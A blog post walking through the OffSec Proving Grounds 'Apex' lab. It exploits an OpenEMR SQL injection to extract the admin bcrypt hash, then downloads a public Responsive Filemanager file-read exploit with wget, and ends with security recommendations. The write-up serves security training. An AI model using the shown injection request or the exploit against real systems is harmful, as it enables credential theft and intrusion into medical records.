---
layout: post
title: "Offsec Proving Grounds - Apex Walkthrough"
subtitle: "Medium Difficulty"
date: 2025-12-05
author: "May Azcarraga"
categories: [security, penetration-testing]
tags: [offsec, openemr, sqli, file-manager, rce, linux]
img: ":2025-12-05-apex/Pasted-image-20251205133514.png"
image_viewer_on: true
image_lazy_loader_on: true
---

## Overview

**Challenge/Lab:** Offsec Proving Grounds - Apex  
**Platform:** OffSec Labs  
**Difficulty:** Medium  
**Status:** ✅ Complete

### Summary

In this walkthrough, we exploit an OpenEMR instance vulnerable to SQL injection to extract admin credentials. We also discover a vulnerable Responsive Filemanager that allows arbitrary file read, which we leverage to gain further access to the system.

**OS:** Linux

---

## Reconnaissance & Enumeration

### Initial Scan

We begin with a full port scan using `rustscan`:

```bash
rustscan -a $ip -r 1-65535 --ulimit 5000 -- -A -sC -sV
```

### Web Service Enumeration

Visiting the website, we discover an OpenEMR installation:

![:openemr-home](:2025-12-05-apex/Pasted-image-20251205133514.png)

OpenEMR is an open-source electronic health records and medical practice management application.

![:openemr-login](:2025-12-05-apex/Pasted-image-20251205134145.png)

---

## Vulnerability Analysis

### OpenEMR SQL Injection

Exploring the OpenEMR instance, we discover SQL injection vulnerabilities:

![:sqli-discovery](:2025-12-05-apex/Pasted-image-20251205145917.png)

![:sqli-testing](:2025-12-05-apex/Pasted-image-20251205145935.png)

![:sqli-confirmed](:2025-12-05-apex/Pasted-image-20251205145949.png)

**Reference:** [OpenEMR Insecurity PDF](https://www.open-emr.org/wiki/images/1/11/Openemr_insecurity.pdf)

![:openemr-docs](:2025-12-05-apex/Pasted-image-20251205151303.png)

![:openemr-vulns](:2025-12-05-apex/Pasted-image-20251205151353.png)

### Exploiting SQL Injection

Using SQL injection to extract password hashes:

```
GET /openemr/portal/add_edit_event_user.php?eid=1%20AND%20EXTRACTVALUE(0,CONCAT(0x5c,(select+substring(password,32,60)+FROM+users_secure+LIMIT+1))) HTTP/1.1
```

![:sqli-extraction](:2025-12-05-apex/Pasted-image-20251205160746.png)

![:password-hash](:2025-12-05-apex/Pasted-image-20251205160734.png)

![:hash-details](:2025-12-05-apex/Pasted-image-20251205160710.png)

**Extracted hash:**
```
$2a$05$bJcIfCBjN5Fuh0K9qfoe0eRJqMdM49sWvuSGqv84VMMAkLgkK8XnC
```

**User:** admin

![:admin-user](:2025-12-05-apex/Pasted-image-20251205155227.png)

![:hash-cracking](:2025-12-05-apex/Pasted-image-20251205155319.png)

![:credentials-found](:2025-12-05-apex/Pasted-image-20251205160219.png)

![:admin-access](:2025-12-05-apex/Pasted-image-20251205160358.png)

![:admin-panel](:2025-12-05-apex/Pasted-image-20251205160852.png)

---

## Exploitation

### Tools Used

| Tool | Purpose |
|------|---------|
| rustscan | Port scanning |
| Burp Suite | SQL injection exploitation |
| gobuster | Directory enumeration |
| Responsive Filemanager exploit | File read vulnerability |

### Responsive Filemanager Vulnerability

During enumeration, we discover a Responsive Filemanager installation:

![:filemanager-discovery](:2025-12-05-apex/Pasted-image-20251205163224.png)

![:filemanager-access](:2025-12-05-apex/Pasted-image-20251205163315.png)

Using gobuster to enumerate the filemanager:

```bash
gobuster dir -w /usr/share/wordlists/seclists/Discovery/Web-Content/big.txt -u http://apex/filemanager
```

**Results:**
- `/config` - Configuration directory
- `/css`, `/js`, `/img` - Static resources
- `/include` - Include files
- `/lang` - Language files

An exploit is available for Responsive Filemanager:

**Exploit:** [https://github.com/dev-team-12x/responsive_filemanager](https://github.com/dev-team-12x/responsive_filemanager)

```bash
wget https://raw.githubusercontent.com/dev-team-12x/responsive_filemanager/refs/heads/main/responsive_filemanager_file_read.py
```

This exploit allows arbitrary file read from the server.

![:filemanager-exploit](:2025-12-05-apex/Pasted-image-20251205163451.png)

---

## Key Findings & Lessons Learned

### What Worked Well
- **SQL injection** in OpenEMR allowed credential extraction
- **Directory enumeration** revealed the Responsive Filemanager installation
- **Public exploits** were available for both vulnerabilities
- **Multiple attack vectors** provided redundant paths to compromise

### Challenges Encountered
- **Challenge:** Cracking the bcrypt password hash
- **Resolution:** Used appropriate hashcat mode for bcrypt hashes

- **Challenge:** Finding additional exploitation paths beyond OpenEMR
- **Resolution:** Thorough directory enumeration revealed the filemanager

### Key Takeaways
- Medical applications like OpenEMR often have known vulnerabilities
- SQL injection remains a critical vulnerability in web applications
- File managers can provide additional attack surface
- Always enumerate all discovered web applications thoroughly
- Multiple vulnerabilities often exist on the same system
- Public exploits and documentation are valuable resources

### Security Recommendations
1. **Update OpenEMR:** Keep OpenEMR updated to patch known vulnerabilities
2. **Input Validation:** Sanitize all user input to prevent SQL injection
3. **Remove Unnecessary Components:** Remove unused file managers and applications
4. **Strong Passwords:** Use strong, unique passwords for all accounts
5. **Principle of Least Privilege:** Restrict database and file system access
6. **Regular Security Audits:** Audit web applications for known vulnerabilities
7. **Web Application Firewall:** Consider implementing a WAF to detect/block attacks

---

## References

- [OpenEMR Official Website](https://www.open-emr.org/)
- [OpenEMR Insecurity PDF](https://www.open-emr.org/wiki/images/1/11/Openemr_insecurity.pdf)
- [Responsive Filemanager Exploit](https://github.com/dev-team-12x/responsive_filemanager)
- [HackTricks - SQL Injection](https://book.hacktricks.xyz/pentesting-web/sql-injection)

---

**Status:** ✅ Complete  
**Last Updated:** 2025-12-05
